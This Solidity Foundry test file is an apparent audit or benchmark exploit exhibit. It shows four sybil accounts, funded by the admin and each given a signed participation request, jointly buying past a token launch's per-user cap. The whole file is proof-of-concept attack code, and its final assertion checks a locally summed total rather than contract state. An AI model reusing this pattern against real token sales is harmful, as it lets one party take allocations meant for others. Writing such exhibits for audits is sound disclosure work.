// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_31_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();

        uint256 numAccounts = 4;
        address[] memory attackers = new address[](numAccounts);
        for (uint256 i = 0; i < numAccounts; i++) {
            attackers[i] = address(uint160(0xBEEF0000 + i));
            _attacker(attackers[i]);
        }

        _fundAttackers(attackers, 1000 * 10 ** 18);
        uint256 totalTokens = _sybilParticipate(attackers);

        assertGt(totalTokens, 3000 * 10 ** 18, "sybil did not bypass per-user cap");
    }

    function _fundAttackers(address[] memory attackers, uint256 amount) private {
        vm.startPrank(admin.addr);
        for (uint256 i = 0; i < attackers.length; i++) {
            currency.transfer(attackers[i], amount);
        }
        vm.stopPrank();
    }

    function _sybilParticipate(address[] memory attackers) private returns (uint256 total) {
        for (uint256 i = 0; i < attackers.length; i++) {
            ParticipationRequest memory req = ParticipationRequest({
                chainId: block.chainid,
                launchId: testLaunchId,
                launchGroupId: testLaunchGroupId,
                launchParticipationId: keccak256(abi.encode("part", i)),
                userId: keccak256(abi.encode("user", i)),
                userAddress: attackers[i],
                tokenAmount: 1000 * 10 ** 18,
                currency: address(currency),
                requestExpiresAt: block.timestamp + 1 hours
            });
            bytes memory sig = _signRequest(abi.encode(req));

            vm.startPrank(attackers[i]);
            currency.approve(address(launch), 1000 * 10 ** 18);
            launch.participate(req, sig);
            vm.stopPrank();

            total += 1000 * 10 ** 18;
        }
    }
}
